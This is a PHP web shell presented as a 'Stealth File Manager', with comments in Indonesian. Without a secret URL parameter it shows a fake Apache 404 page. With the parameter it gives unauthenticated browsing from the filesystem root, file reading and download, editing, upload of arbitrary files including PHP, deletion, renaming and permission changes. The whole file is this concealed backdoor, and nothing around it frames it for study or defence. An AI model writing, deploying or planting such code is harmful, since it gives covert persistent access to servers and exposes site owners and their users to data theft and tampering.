<?php
/**
 * Stealth File Manager
 * Only accessible with secret parameter
 */

error_reporting(0);
date_default_timezone_set('Asia/Jakarta');

// =============================================
// SECRET PARAMETER - GANTI SESUAI KEINGINAN ANDA
// =============================================
$secret = 'ganteng'; // Ganti dengan kata rahasia Anda

// Cek apakah ada parameter rahasia
if (!isset($_GET[$secret])) {
    // Tampilkan 404 Not Found
    http_response_code(404);
    ?>
<!DOCTYPE html>
<html>
<head>
    <title>404 Not Found</title>
    <style>
        body {
            background: #1a1a2e;
            color: #eee;
            font-family: Arial, sans-serif;
            display: flex;
            justify-content: center;
            align-items: center;
            height: 100vh;
            margin: 0;
        }
        .container {
            text-align: center;
        }
        h1 {
            font-size: 72px;
            color: #e94560;
            margin-bottom: 10px;
        }
        .sub {
            color: #6c757d;
            font-size: 18px;
        }
        .footer {
            margin-top: 30px;
            color: #4a5568;
            font-size: 14px;
        }
    </style>
</head>
<body>
    <div class="container">
        <h1>404</h1>
        <p class="sub">Not Found</p>
        <p style="color:#6c757d;">The requested URL was not found on this server.</p>
        <div class="footer">Apache/2.4.41 (Ubuntu) Server</div>
    </div>
</body>
</html>
    <?php
    exit;
}

// =============================================
// FILE MANAGER CODE - HANYA BISA DIAKSES DENGAN PARAMETER RAHASIA
// =============================================

// Security: Basic protection
error_reporting(0);
date_default_timezone_set('Asia/Jakarta');

// Get current directory - NO RESTRICTIONS
function getCurrentDirectory() {
    $path = isset($_GET['path']) ? $_GET['path'] : getcwd();
    
    // Clean path and prevent basic traversal attacks
    $path = str_replace('\\', '/', $path);
    $path = preg_replace('/\.\.+/', '', $path);
    $path = realpath($path);
    
    if ($path === false) {
        $path = getcwd();
    }
    return $path;
}

$currentPath = getCurrentDirectory();

// Handle file operations
function formatSize($size) {
    $units = ['B', 'KB', 'MB', 'GB', 'TB'];
    $i = 0;
    while ($size >= 1024 && $i < count($units) - 1) {
        $size /= 1024;
        $i++;
    }
    return round($size, 2) . ' ' . $units[$i];
}

function formatDate($timestamp) {
    return date('Y-m-d H:i:s', $timestamp);
}

// Handle file actions
if (isset($_POST['action'])) {
    $action = $_POST['action'];
    $filePath = isset($_POST['filepath']) ? $_POST['filepath'] : '';
    $filePath = str_replace('\\', '/', $filePath);
    $filePath = preg_replace('/\.\.+/', '', $filePath);
    $filePath = realpath($filePath);
    
    if ($filePath !== false) {
        switch ($action) {
            case 'delete':
                if (is_file($filePath) && unlink($filePath)) {
                    $message = 'File deleted successfully!';
                } elseif (is_dir($filePath) && rmdir($filePath)) {
                    $message = 'Folder deleted successfully!';
                } else {
                    $message = 'Failed to delete! Make sure folder is empty.';
                }
                break;
                
            case 'rename':
                $newName = isset($_POST['newname']) ? trim($_POST['newname']) : '';
                if (!empty($newName)) {
                    $newName = str_replace('\\', '/', $newName);
                    $newName = preg_replace('/\.\.+/', '', $newName);
                    $newPath = dirname($filePath) . '/' . basename($newName);
                    if (rename($filePath, $newPath)) {
                        $message = 'Renamed successfully!';
                    } else {
                        $message = 'Failed to rename!';
                    }
                }
                break;
                
            case 'chmod':
                $perms = isset($_POST['permissions']) ? octdec($_POST['permissions']) : 0644;
                if (chmod($filePath, $perms)) {
                    $message = 'Permissions changed successfully!';
                } else {
                    $message = 'Failed to change permissions!';
                }
                break;
        }
    } else {
        $message = 'Invalid file path!';
    }
}

// Handle file upload
if (isset($_FILES['uploaded_file']) && $_FILES['uploaded_file']['error'] === UPLOAD_ERR_OK) {
    $targetPath = $currentPath . '/' . basename($_FILES['uploaded_file']['name']);
    $targetPath = str_replace('\\', '/', $targetPath);
    $targetPath = preg_replace('/\.\.+/', '', $targetPath);
    
    if (move_uploaded_file($_FILES['uploaded_file']['tmp_name'], $targetPath)) {
        $message = 'File uploaded successfully!';
    } else {
        $message = 'Upload failed!';
    }
}

// Handle create folder
if (isset($_POST['create_folder'])) {
    $folderName = trim($_POST['folder_name']);
    $folderName = str_replace('\\', '/', $folderName);
    $folderName = preg_replace('/\.\.+/', '', $folderName);
    
    if (!empty($folderName)) {
        $newFolder = $currentPath . '/' . basename($folderName);
        if (mkdir($newFolder, 0755)) {
            $message = 'Folder created successfully!';
        } else {
            $message = 'Failed to create folder!';
        }
    }
}

// Handle create file
if (isset($_POST['create_file'])) {
    $fileName = trim($_POST['file_name']);
    $fileContent = isset($_POST['file_content']) ? $_POST['file_content'] : '';
    $fileName = str_replace('\\', '/', $fileName);
    $fileName = preg_replace('/\.\.+/', '', $fileName);
    
    if (!empty($fileName)) {
        $newFile = $currentPath . '/' . basename($fileName);
        if (file_put_contents($newFile, $fileContent)) {
            $message = 'File created successfully!';
        } else {
            $message = 'Failed to create file!';
        }
    }
}

// Handle file edit
if (isset($_POST['save_file'])) {
    $editFile = isset($_POST['edit_file']) ? $_POST['edit_file'] : '';
    $content = isset($_POST['content']) ? $_POST['content'] : '';
    $editFile = str_replace('\\', '/', $editFile);
    $editFile = preg_replace('/\.\.+/', '', $editFile);
    $editFile = realpath($editFile);
    
    if (!empty($editFile) && $editFile !== false) {
        if (file_put_contents($editFile, $content)) {
            $message = 'File saved successfully!';
        } else {
            $message = 'Failed to save file!';
        }
    }
}

// Handle view file
if (isset($_GET['action']) && $_GET['action'] === 'view' && isset($_GET['path'])) {
    $viewPath = $_GET['path'];
    $viewPath = str_replace('\\', '/', $viewPath);
    $viewPath = preg_replace('/\.\.+/', '', $viewPath);
    $viewPath = realpath($viewPath);
    
    if ($viewPath !== false && is_file($viewPath)) {
        header('Content-Type: text/plain');
        readfile($viewPath);
        exit;
    } else {
        http_response_code(404);
        echo 'File not found or not readable.';
        exit;
    }
}

// Scan directory
$items = [];
if (is_readable($currentPath)) {
    $files = scandir($currentPath);
    foreach ($files as $item) {
        if ($item == '.' || $item == '..') continue;
        $fullPath = $currentPath . '/' . $item;
        $items[] = [
            'name' => $item,
            'path' => $fullPath,
            'is_dir' => is_dir($fullPath),
            'is_readable' => is_readable($fullPath),
            'is_writable' => is_writable($fullPath),
            'size' => is_file($fullPath) ? filesize($fullPath) : 0,
            'modified' => filemtime($fullPath),
            'permissions' => substr(sprintf('%o', fileperms($fullPath)), -4),
            'owner' => function_exists('posix_getpwuid') ? posix_getpwuid(fileowner($fullPath))['name'] : fileowner($fullPath)
        ];
    }
}

// Sort: folders first, then files
usort($items, function($a, $b) {
    if ($a['is_dir'] && !$b['is_dir']) return -1;
    if (!$a['is_dir'] && $b['is_dir']) return 1;
    return strcasecmp($a['name'], $b['name']);
});

// Get root path info
$rootPaths = ['/' => '/'];
if (DIRECTORY_SEPARATOR === '\\') {
    $drives = preg_split('/\s+/', shell_exec('wmic logicaldisk get name'));
    array_shift($drives);
    $rootPaths = [];
    foreach ($drives as $drive) {
        if (!empty($drive)) {
            $rootPaths[trim($drive) . '\\'] = trim($drive) . '\\';
        }
    }
    if (empty($rootPaths)) {
        $rootPaths = ['C:\\' => 'C:\\'];
    }
}
?>
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>File Manager</title>
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.2/dist/css/bootstrap.min.css" rel="stylesheet">
    <link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.5.0/css/all.min.css">
    <style>
        body {
            background: #1a1a2e;
            color: #eee;
            padding: 20px;
        }
        .container {
            max-width: 1300px;
            margin: 0 auto;
        }
        .file-manager-card {
            background: #16213e;
            border-radius: 15px;
            padding: 20px;
            box-shadow: 0 10px 30px rgba(0,0,0,0.5);
            margin-bottom: 20px;
            border: 1px solid #0f3460;
        }
        .file-manager-card:hover {
            border-color: #533483;
        }
        .current-path {
            background: #0f3460;
            padding: 10px 15px;
            border-radius: 10px;
            word-break: break-all;
            color: #a8d8ea;
            font-family: monospace;
            font-size: 14px;
        }
        .file-item {
            transition: all 0.3s;
            border-bottom: 1px solid #1a1a3e;
        }
        .file-item:hover {
            background: #1a1a3e;
            transform: translateX(5px);
        }
        .file-icon-folder {
            color: #f5a623;
        }
        .file-icon-text {
            color: #7ec8e3;
        }
        .btn-custom {
            background: #0f3460;
            border: none;
            color: #fff;
            transition: all 0.3s;
        }
        .btn-custom:hover {
            background: #533483;
            color: #fff;
            transform: translateY(-2px);
        }
        .btn-success-custom {
            background: #11999e;
            border: none;
            color: #fff;
        }
        .btn-success-custom:hover {
            background: #0e7a7e;
            color: #fff;
        }
        .modal-content {
            background: #16213e;
            color: #eee;
            border: 1px solid #0f3460;
        }
        .modal-header {
            border-bottom: 1px solid #0f3460;
        }
        .modal-footer {
            border-top: 1px solid #0f3460;
        }
        .form-control {
            background: #0f3460;
            border: 1px solid #1a1a4e;
            color: #fff;
        }
        .form-control:focus {
            background: #1a1a4e;
            border-color: #533483;
            color: #fff;
            box-shadow: 0 0 0 0.2rem rgba(83, 52, 131, 0.25);
        }
        .upload-area {
            border: 2px dashed #0f3460;
            padding: 30px;
            text-align: center;
            border-radius: 10px;
            transition: all 0.3s;
            cursor: pointer;
        }
        .upload-area:hover {
            border-color: #533483;
            background: #1a1a3e;
        }
        .search-box {
            background: #0f3460;
            border: none;
            color: #fff;
            border-radius: 20px;
            padding: 8px 20px;
        }
        .search-box:focus {
            background: #1a1a4e;
            box-shadow: 0 0 0 0.2rem rgba(83, 52, 131, 0.25);
        }
        .stats-badge {
            background: #0f3460;
            padding: 5px 15px;
            border-radius: 20px;
            font-size: 0.9em;
        }
        .toast-container {
            position: fixed;
            top: 20px;
            right: 20px;
            z-index: 9999;
        }
        .root-drives .btn {
            margin: 2px;
        }
        .status-badge {
            font-size: 0.8em;
            padding: 2px 8px;
            border-radius: 10px;
        }
        .status-readable {
            background: #11999e;
            color: #fff;
        }
        .status-unreadable {
            background: #e94560;
            color: #fff;
        }
        .path-input {
            background: #0f3460;
            border: none;
            color: #fff;
            font-family: monospace;
        }
        .secret-indicator {
            background: #e94560;
            padding: 3px 12px;
            border-radius: 20px;
            font-size: 12px;
            color: #fff;
            display: inline-block;
        }
        ::-webkit-scrollbar {
            width: 10px;
        }
        ::-webkit-scrollbar-track {
            background: #1a1a2e;
        }
        ::-webkit-scrollbar-thumb {
            background: #0f3460;
            border-radius: 5px;
        }
        ::-webkit-scrollbar-thumb:hover {
            background: #533483;
        }
    </style>
</head>
<body>

<!-- Toast Messages -->
<div class="toast-container">
    <?php if (isset($message)): ?>
    <div class="toast show" role="alert" aria-live="assertive" aria-atomic="true">
        <div class="toast-header bg-success text-white">
            <i class="fas fa-check-circle me-2"></i>
            <strong class="me-auto">Notification</strong>
            <button type="button" class="btn-close btn-close-white" data-bs-dismiss="toast"></button>
        </div>
        <div class="toast-body bg-dark text-white">
            <?php echo htmlspecialchars($message); ?>
        </div>
    </div>
    <?php endif; ?>
</div>

<div class="container">
    <!-- Header -->
    <div class="file-manager-card">
        <div class="row align-items-center">
            <div class="col-md-6">
                <h2><i class="fas fa-folder-open text-warning"></i> File Manager</h2>
                <p class="text-muted mb-0">
                    <span class="secret-indicator"><i class="fas fa-lock"></i> Secret Mode</span>
                </p>
            </div>
            <div class="col-md-6 text-end">
                <span class="stats-badge">
                    <i class="fas fa-file me-1"></i>
                    <?php echo count(array_filter($items, function($item) { return !$item['is_dir']; })); ?> files
                </span>
                <span class="stats-badge ms-2">
                    <i class="fas fa-folder me-1"></i>
                    <?php echo count(array_filter($items, function($item) { return $item['is_dir']; })); ?> folders
                </span>
                <span class="stats-badge ms-2">
                    <i class="fas fa-server me-1"></i>
                    <?php echo php_uname('n'); ?>
                </span>
            </div>
        </div>
    </div>

    <!-- Root Drives / Quick Navigation -->
    <div class="file-manager-card">
        <div class="row align-items-center">
            <div class="col-md-12">
                <div class="root-drives">
                    <span class="text-muted me-2"><i class="fas fa-sitemap"></i> Quick Access:</span>
                    <?php foreach ($rootPaths as $display => $path): ?>
                        <a href="?<?php echo $secret; ?>=1&path=<?php echo urlencode($path); ?>" class="btn btn-sm btn-custom">
                            <i class="fas fa-hdd"></i> <?php echo htmlspecialchars($display); ?>
                        </a>
                    <?php endforeach; ?>
                    <a href="?<?php echo $secret; ?>=1&path=/" class="btn btn-sm btn-custom">
                        <i class="fas fa-home"></i> Root (/)
                    </a>
                    <a href="?<?php echo $secret; ?>=1&path=<?php echo urlencode(getcwd()); ?>" class="btn btn-sm btn-custom">
                        <i class="fas fa-undo"></i> Reset
                    </a>
                </div>
            </div>
        </div>
    </div>

    <!-- Current Path & Actions -->
    <div class="file-manager-card">
        <div class="row align-items-center">
            <div class="col-md-8">
                <div class="current-path">
                    <i class="fas fa-location-dot me-2 text-warning"></i>
                    <span id="currentPathDisplay"><?php echo htmlspecialchars($currentPath); ?></span>
                </div>
            </div>
            <div class="col-md-4 text-end">
                <button class="btn btn-custom btn-sm" data-bs-toggle="modal" data-bs-target="#uploadModal">
                    <i class="fas fa-upload"></i> Upload
                </button>
                <button class="btn btn-custom btn-sm" data-bs-toggle="modal" data-bs-target="#folderModal">
                    <i class="fas fa-folder-plus"></i> New Folder
                </button>
                <button class="btn btn-custom btn-sm" data-bs-toggle="modal" data-bs-target="#fileModal">
                    <i class="fas fa-file-plus"></i> New File
                </button>
                <button class="btn btn-custom btn-sm" onclick="goToPath()">
                    <i class="fas fa-arrow-right"></i> Go
                </button>
            </div>
        </div>
        <div class="row mt-2">
            <div class="col-md-12">
                <div class="input-group">
                    <span class="input-group-text bg-dark text-light">Path</span>
                    <input type="text" class="form-control path-input" id="quickPathInput" 
                           placeholder="Enter absolute path (e.g., /var/www)" 
                           value="<?php echo htmlspecialchars($currentPath); ?>">
                    <button class="btn btn-custom" onclick="goToPath()">
                        <i class="fas fa-arrow-right"></i> Navigate
                    </button>
                </div>
            </div>
        </div>
    </div>

    <!-- File Listing -->
    <div class="file-manager-card">
        <div class="table-responsive">
            <table class="table table-dark table-hover" id="fileTable">
                <thead>
                    <tr>
                        <th>Name</th>
                        <th>Size</th>
                        <th>Modified</th>
                        <th>Permissions</th>
                        <th>Status</th>
                        <th>Actions</th>
                    </tr>
                </thead>
                <tbody>
                    <?php if ($currentPath !== '/' && $currentPath !== getcwd()): ?>
                    <tr class="file-item">
                        <td colspan="6">
                            <a href="?<?php echo $secret; ?>=1&path=<?php echo urlencode(dirname($currentPath)); ?>" class="text-warning">
                                <i class="fas fa-arrow-up me-2"></i> .. (Parent Directory)
                            </a>
                        </td>
                    </tr>
                    <?php endif; ?>

                    <?php foreach ($items as $item): ?>
                    <tr class="file-item">
                        <td>
                            <?php if ($item['is_dir']): ?>
                                <i class="fas fa-folder file-icon-folder"></i>
                                <a href="?<?php echo $secret; ?>=1&path=<?php echo urlencode($item['path']); ?>" class="text-light">
                                    <?php echo htmlspecialchars($item['name']); ?>
                                </a>
                            <?php else: ?>
                                <i class="fas fa-file file-icon-text"></i>
                                <a href="#" class="text-light" onclick="viewFile('<?php echo htmlspecialchars($item['path']); ?>')">
                                    <?php echo htmlspecialchars($item['name']); ?>
                                </a>
                            <?php endif; ?>
                        </td>
                        <td><?php echo $item['is_dir'] ? '--' : formatSize($item['size']); ?></td>
                        <td><?php echo formatDate($item['modified']); ?></td>
                        <td><code><?php echo $item['permissions']; ?></code></td>
                        <td>
                            <?php if ($item['is_readable']): ?>
                                <span class="status-badge status-readable"><i class="fas fa-check"></i> R</span>
                            <?php else: ?>
                                <span class="status-badge status-unreadable"><i class="fas fa-times"></i> R</span>
                            <?php endif; ?>
                            <?php if ($item['is_writable']): ?>
                                <span class="status-badge status-readable"><i class="fas fa-check"></i> W</span>
                            <?php else: ?>
                                <span class="status-badge status-unreadable"><i class="fas fa-times"></i> W</span>
                            <?php endif; ?>
                        </td>
                        <td>
                            <div class="btn-group btn-group-sm">
                                <?php if (!$item['is_dir']): ?>
                                <button class="btn btn-outline-info" onclick="editFile('<?php echo htmlspecialchars($item['path']); ?>')" title="Edit">
                                    <i class="fas fa-edit"></i>
                                </button>
                                <?php endif; ?>
                                <button class="btn btn-outline-warning" onclick="renameItem('<?php echo htmlspecialchars($item['path']); ?>')" title="Rename">
                                    <i class="fas fa-pencil"></i>
                                </button>
                                <button class="btn btn-outline-secondary" onclick="changePermissions('<?php echo htmlspecialchars($item['path']); ?>')" title="Chmod">
                                    <i class="fas fa-key"></i>
                                </button>
                                <button class="btn btn-outline-danger" onclick="deleteItem('<?php echo htmlspecialchars($item['path']); ?>')" title="Delete">
                                    <i class="fas fa-trash"></i>
                                </button>
                                <?php if (!$item['is_dir']): ?>
                                <button class="btn btn-outline-success" onclick="downloadFile('<?php echo htmlspecialchars($item['path']); ?>')" title="Download">
                                    <i class="fas fa-download"></i>
                                </button>
                                <?php endif; ?>
                            </div>
                        </td>
                    </tr>
                    <?php endforeach; ?>
                </tbody>
            </table>
        </div>
        
        <?php if (empty($items)): ?>
        <div class="text-center text-muted py-4">
            <i class="fas fa-folder-open fa-3x mb-3"></i>
            <p>This directory is empty</p>
        </div>
        <?php endif; ?>
    </div>
</div>

<!-- Upload Modal -->
<div class="modal fade" id="uploadModal" tabindex="-1">
    <div class="modal-dialog">
        <div class="modal-content">
            <div class="modal-header">
                <h5 class="modal-title"><i class="fas fa-upload text-warning"></i> Upload File</h5>
                <button type="button" class="btn-close btn-close-white" data-bs-dismiss="modal"></button>
            </div>
            <form method="post" enctype="multipart/form-data">
                <div class="modal-body">
                    <div class="upload-area" onclick="document.getElementById('fileInput').click()">
                        <i class="fas fa-cloud-upload-alt fa-3x text-muted mb-3"></i>
                        <p class="text-muted">Click to select file or drag and drop</p>
                        <input type="file" name="uploaded_file" id="fileInput" style="display:none" onchange="this.form.submit()">
                    </div>
                    <div class="mt-2 text-muted small">
                        <i class="fas fa-info-circle"></i> Uploading to: <?php echo htmlspecialchars($currentPath); ?>
                    </div>
                </div>
                <div class="modal-footer">
                    <button type="button" class="btn btn-secondary" data-bs-dismiss="modal">Close</button>
                </div>
            </form>
        </div>
    </div>
</div>

<!-- New Folder Modal -->
<div class="modal fade" id="folderModal" tabindex="-1">
    <div class="modal-dialog">
        <div class="modal-content">
            <div class="modal-header">
                <h5 class="modal-title"><i class="fas fa-folder-plus text-warning"></i> Create New Folder</h5>
                <button type="button" class="btn-close btn-close-white" data-bs-dismiss="modal"></button>
            </div>
            <form method="post">
                <div class="modal-body">
                    <input type="text" class="form-control" name="folder_name" placeholder="Enter folder name" required>
                    <div class="mt-2 text-muted small">
                        <i class="fas fa-info-circle"></i> Creating in: <?php echo htmlspecialchars($currentPath); ?>
                    </div>
                </div>
                <div class="modal-footer">
                    <button type="button" class="btn btn-secondary" data-bs-dismiss="modal">Cancel</button>
                    <button type="submit" name="create_folder" class="btn btn-success-custom">Create</button>
                </div>
            </form>
        </div>
    </div>
</div>

<!-- New File Modal -->
<div class="modal fade" id="fileModal" tabindex="-1">
    <div class="modal-dialog modal-lg">
        <div class="modal-content">
            <div class="modal-header">
                <h5 class="modal-title"><i class="fas fa-file-plus text-warning"></i> Create New File</h5>
                <button type="button" class="btn-close btn-close-white" data-bs-dismiss="modal"></button>
            </div>
            <form method="post">
                <div class="modal-body">
                    <input type="text" class="form-control mb-3" name="file_name" placeholder="Enter file name (e.g., index.php)" required>
                    <textarea class="form-control" name="file_content" rows="10" placeholder="Enter file content..."></textarea>
                </div>
                <div class="modal-footer">
                    <button type="button" class="btn btn-secondary" data-bs-dismiss="modal">Cancel</button>
                    <button type="submit" name="create_file" class="btn btn-success-custom">Create</button>
                </div>
            </form>
        </div>
    </div>
</div>

<!-- Edit File Modal -->
<div class="modal fade" id="editModal" tabindex="-1">
    <div class="modal-dialog modal-lg">
        <div class="modal-content">
            <div class="modal-header">
                <h5 class="modal-title"><i class="fas fa-edit text-warning"></i> Edit File</h5>
                <button type="button" class="btn-close btn-close-white" data-bs-dismiss="modal"></button>
            </div>
            <form method="post">
                <div class="modal-body">
                    <input type="hidden" name="edit_file" id="editFilePath">
                    <textarea class="form-control" name="content" id="editFileContent" rows="15"></textarea>
                </div>
                <div class="modal-footer">
                    <button type="button" class="btn btn-secondary" data-bs-dismiss="modal">Cancel</button>
                    <button type="submit" name="save_file" class="btn btn-success-custom">Save</button>
                </div>
            </form>
        </div>
    </div>
</div>

<!-- Rename Modal -->
<div class="modal fade" id="renameModal" tabindex="-1">
    <div class="modal-dialog">
        <div class="modal-content">
            <div class="modal-header">
                <h5 class="modal-title"><i class="fas fa-pencil text-warning"></i> Rename</h5>
                <button type="button" class="btn-close btn-close-white" data-bs-dismiss="modal"></button>
            </div>
            <form method="post">
                <div class="modal-body">
                    <input type="hidden" name="filepath" id="renameFilePath">
                    <input type="text" class="form-control" name="newname" id="renameNewName" placeholder="Enter new name" required>
                </div>
                <div class="modal-footer">
                    <button type="button" class="btn btn-secondary" data-bs-dismiss="modal">Cancel</button>
                    <button type="submit" name="action" value="rename" class="btn btn-warning">Rename</button>
                </div>
            </form>
        </div>
    </div>
</div>

<!-- Chmod Modal -->
<div class="modal fade" id="chmodModal" tabindex="-1">
    <div class="modal-dialog">
        <div class="modal-content">
            <div class="modal-header">
                <h5 class="modal-title"><i class="fas fa-key text-warning"></i> Change Permissions</h5>
                <button type="button" class="btn-close btn-close-white" data-bs-dismiss="modal"></button>
            </div>
            <form method="post">
                <div class="modal-body">
                    <input type="hidden" name="filepath" id="chmodFilePath">
                    <label class="form-label">Permissions (e.g., 0644, 0755)</label>
                    <input type="text" class="form-control" name="permissions" id="chmodPermissions" placeholder="0644" required>
                    <div class="mt-2">
                        <small class="text-muted">
                            <i class="fas fa-info-circle"></i> 
                            Common: 0644 (files), 0755 (folders), 0777 (full access)
                        </small>
                    </div>
                </div>
                <div class="modal-footer">
                    <button type="button" class="btn btn-secondary" data-bs-dismiss="modal">Cancel</button>
                    <button type="submit" name="action" value="chmod" class="btn btn-info">Change</button>
                </div>
            </form>
        </div>
    </div>
</div>

<!-- Delete Modal -->
<div class="modal fade" id="deleteModal" tabindex="-1">
    <div class="modal-dialog">
        <div class="modal-content">
            <div class="modal-header">
                <h5 class="modal-title text-danger"><i class="fas fa-trash"></i> Delete</h5>
                <button type="button" class="btn-close btn-close-white" data-bs-dismiss="modal"></button>
            </div>
            <form method="post">
                <div class="modal-body">
                    <input type="hidden" name="filepath" id="deleteFilePath">
                    <p>Are you sure you want to delete this item?</p>
                    <p class="text-danger">This action cannot be undone!</p>
                    <div class="alert alert-warning">
                        <i class="fas fa-exclamation-triangle"></i>
                        <span id="deleteItemName"></span>
                    </div>
                </div>
                <div class="modal-footer">
                    <button type="button" class="btn btn-secondary" data-bs-dismiss="modal">Cancel</button>
                    <button type="submit" name="action" value="delete" class="btn btn-danger">Delete</button>
                </div>
            </form>
        </div>
    </div>
</div>

<!-- View File Modal -->
<div class="modal fade" id="viewModal" tabindex="-1">
    <div class="modal-dialog modal-lg">
        <div class="modal-content">
            <div class="modal-header">
                <h5 class="modal-title"><i class="fas fa-eye text-warning"></i> View File</h5>
                <button type="button" class="btn-close btn-close-white" data-bs-dismiss="modal"></button>
            </div>
            <div class="modal-body">
                <div class="mb-3">
                    <strong>File:</strong> <span id="viewFileName" class="text-info"></span>
                </div>
                <pre id="viewFileContent" style="background:#0f3460; padding:15px; border-radius:10px; max-height:400px; overflow:auto; white-space:pre-wrap;"></pre>
            </div>
            <div class="modal-footer">
                <button type="button" class="btn btn-secondary" data-bs-dismiss="modal">Close</button>
                <button type="button" class="btn btn-success-custom" onclick="editViewedFile()">
                    <i class="fas fa-edit"></i> Edit
                </button>
            </div>
        </div>
    </div>
</div>

<!-- Search Bar -->
<div class="file-manager-card">
    <div class="row">
        <div class="col-md-6">
            <div class="input-group">
                <span class="input-group-text bg-dark text-light"><i class="fas fa-search"></i></span>
                <input type="text" class="form-control search-box" id="searchInput" 
                       placeholder="Search files and folders..." onkeyup="filterTable()">
            </div>
        </div>
        <div class="col-md-6 text-end">
            <span class="text-muted">
                <i class="fas fa-info-circle"></i> Click on file name to view
            </span>
        </div>
    </div>
</div>

<script src="https://cdn.jsdelivr.net/npm/bootstrap@5.3.2/dist/js/bootstrap.bundle.min.js"></script>
<script>
// Toast auto dismiss
document.addEventListener('DOMContentLoaded', function() {
    var toasts = document.querySelectorAll('.toast');
    toasts.forEach(function(toast) {
        setTimeout(function() {
            var bsToast = bootstrap.Toast.getInstance(toast);
            if (bsToast) bsToast.hide();
        }, 5000);
    });
});

var viewedFilePath = '';

function viewFile(path) {
    viewedFilePath = path;
    fetch('?<?php echo $secret; ?>=1&action=view&path=' + encodeURIComponent(path))
        .then(response => response.text())
        .then(data => {
            document.getElementById('viewFileName').textContent = path;
            document.getElementById('viewFileContent').textContent = data;
            var modal = new bootstrap.Modal(document.getElementById('viewModal'));
            modal.show();
        })
        .catch(error => {
            alert('Error loading file: ' + error);
        });
}

function editViewedFile() {
    if (viewedFilePath) {
        var modal = bootstrap.Modal.getInstance(document.getElementById('viewModal'));
        modal.hide();
        editFile(viewedFilePath);
    }
}

function editFile(path) {
    fetch('?<?php echo $secret; ?>=1&action=view&path=' + encodeURIComponent(path))
        .then(response => response.text())
        .then(data => {
            document.getElementById('editFilePath').value = path;
            document.getElementById('editFileContent').value = data;
            var modal = new bootstrap.Modal(document.getElementById('editModal'));
            modal.show();
        })
        .catch(error => {
            alert('Error loading file: ' + error);
        });
}

function renameItem(path) {
    document.getElementById('renameFilePath').value = path;
    document.getElementById('renameNewName').value = path.split('/').pop();
    var modal = new bootstrap.Modal(document.getElementById('renameModal'));
    modal.show();
}

function changePermissions(path) {
    document.getElementById('chmodFilePath').value = path;
    var modal = new bootstrap.Modal(document.getElementById('chmodModal'));
    modal.show();
}

function deleteItem(path) {
    document.getElementById('deleteFilePath').value = path;
    document.getElementById('deleteItemName').textContent = 'Item: ' + path;
    var modal = new bootstrap.Modal(document.getElementById('deleteModal'));
    modal.show();
}

function downloadFile(path) {
    window.location.href = '?<?php echo $secret; ?>=1&action=download&file=' + encodeURIComponent(path);
}

function goToPath() {
    var path = document.getElementById('quickPathInput').value;
    if (path.trim()) {
        window.location.href = '?<?php echo $secret; ?>=1&path=' + encodeURIComponent(path.trim());
    }
}

document.getElementById('quickPathInput').addEventListener('keypress', function(e) {
    if (e.key === 'Enter') {
        goToPath();
    }
});

function filterTable() {
    var input = document.getElementById('searchInput');
    var filter = input.value.toLowerCase();
    var table = document.getElementById('fileTable');
    var rows = table.getElementsByTagName('tr');
    
    for (var i = 1; i < rows.length; i++) {
        var row = rows[i];
        var text = row.textContent.toLowerCase();
        row.style.display = text.includes(filter) ? '' : 'none';
    }
}
</script>

<?php
// Handle download
if (isset($_GET['action']) && $_GET['action'] === 'download' && isset($_GET['file'])) {
    $downloadPath = $_GET['file'];
    $downloadPath = str_replace('\\', '/', $downloadPath);
    $downloadPath = preg_replace('/\.\.+/', '', $downloadPath);
    $downloadPath = realpath($downloadPath);
    
    if ($downloadPath !== false && is_file($downloadPath)) {
        header('Content-Type: application/octet-stream');
        header('Content-Disposition: attachment; filename="' . basename($downloadPath) . '"');
        header('Content-Length: ' . filesize($downloadPath));
        readfile($downloadPath);
        exit;
    } else {
        http_response_code(404);
        echo 'File not found.';
        exit;
    }
}
?>

</body>
</html>
